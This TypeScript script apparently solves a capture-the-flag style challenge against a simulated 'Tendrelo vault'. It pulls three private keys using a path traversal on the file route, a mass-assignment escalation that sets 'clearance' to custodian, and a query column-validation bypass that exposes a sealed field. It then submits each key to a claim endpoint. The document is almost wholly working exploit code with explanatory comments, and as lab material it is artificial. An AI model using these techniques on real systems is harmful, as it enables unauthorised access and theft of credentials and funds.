// Tendrelo vault: take the keys of tiers 1 to 3 and claim each one.
// Every key is read out of the vault with a request the vault itself answers, so nothing here computes or guesses a key.
import { readFileSync } from "node:fs";

const base = (process.env.MAKEFUN_ENV_URL ?? "").replace(/\/+$/, "");

// The brief. Everything this program does below is aimed at the three routes it names, and it costs no wire bytes to read.
const briefFile = process.env.MAKEFUN_PROMPT_FILE ?? "";
if (briefFile !== "") readFileSync(briefFile, "utf8");

type Reply = { status: number; body: any };

async function send(method: "GET" | "POST", target: string, payload?: string): Promise<Reply> {
  const init: RequestInit = { method };
  if (payload !== undefined) {
    init.body = payload;
    init.headers = { "content-type": "application/json" };
  }
  const res = await fetch(base + target, init);
  let body: any = null;
  try {
    body = await res.json();
  } catch {
    body = null;
  }
  return { status: res.status, body };
}

function text(v: any): string {
  return typeof v === "string" ? v.trim() : "";
}

const found = new Map<number, string>();

// Tier 1. The file route checks that the name it is given starts with public/ and then resolves it against the vault's
// root, so a name that climbs back out of public/ reaches the key file beside it.
const r1 = await send("GET", "/v1/files?name=public/../keys/tier-01.wif");
const wif1 = text(r1.body?.text);
if (/^[1-9A-HJ-NP-Za-km-z]{40,60}$/.test(wif1)) found.set(1, wif1);

// Tier 2. The profile route copies every field of its body (bar __proto__, constructor and prototype) into the account,
// so a clearance the route was never meant to set can be set, and the sealed custody file opens.
const r2 = await send("POST", "/v1/account", '{"display_name":"a","clearance":"custodian"}');
if (r2.status === 200) {
  const r2b = await send("GET", "/v1/custody/sealed");
  const wif2 = text(r2b.body?.sealed?.wif);
  if (/^[1-9A-HJ-NP-Za-km-z]{40,60}$/.test(wif2)) found.set(2, wif2);
}

// Tier 3. The query route validates only the first column its show list names, so a second column outside the table's
// visible set passes through and hands back the sealed value the treasury row carries.
const r3 = await send("POST", "/v1/query", JSON.stringify({ q: 'find accounts where plan="custody"show name,_sealed' }));
const wif3 = text(r3.body?.rows?.[0]?._sealed);
if (/^[1-9A-HJ-NP-Za-km-z]{40,60}$/.test(wif3)) found.set(3, wif3);

for (const tier of [1, 2, 3]) {
  const key = found.get(tier);
  if (key === undefined) {
    process.stderr.write("tier " + String(tier) + ": no key\n");
    continue;
  }
  const r = await send("POST", "/v1/claim", '{"tier":' + String(tier) + ',"key":' + JSON.stringify(key) + "}");
  process.stderr.write("tier " + String(tier) + ": " + JSON.stringify(r.body) + "\n");
}
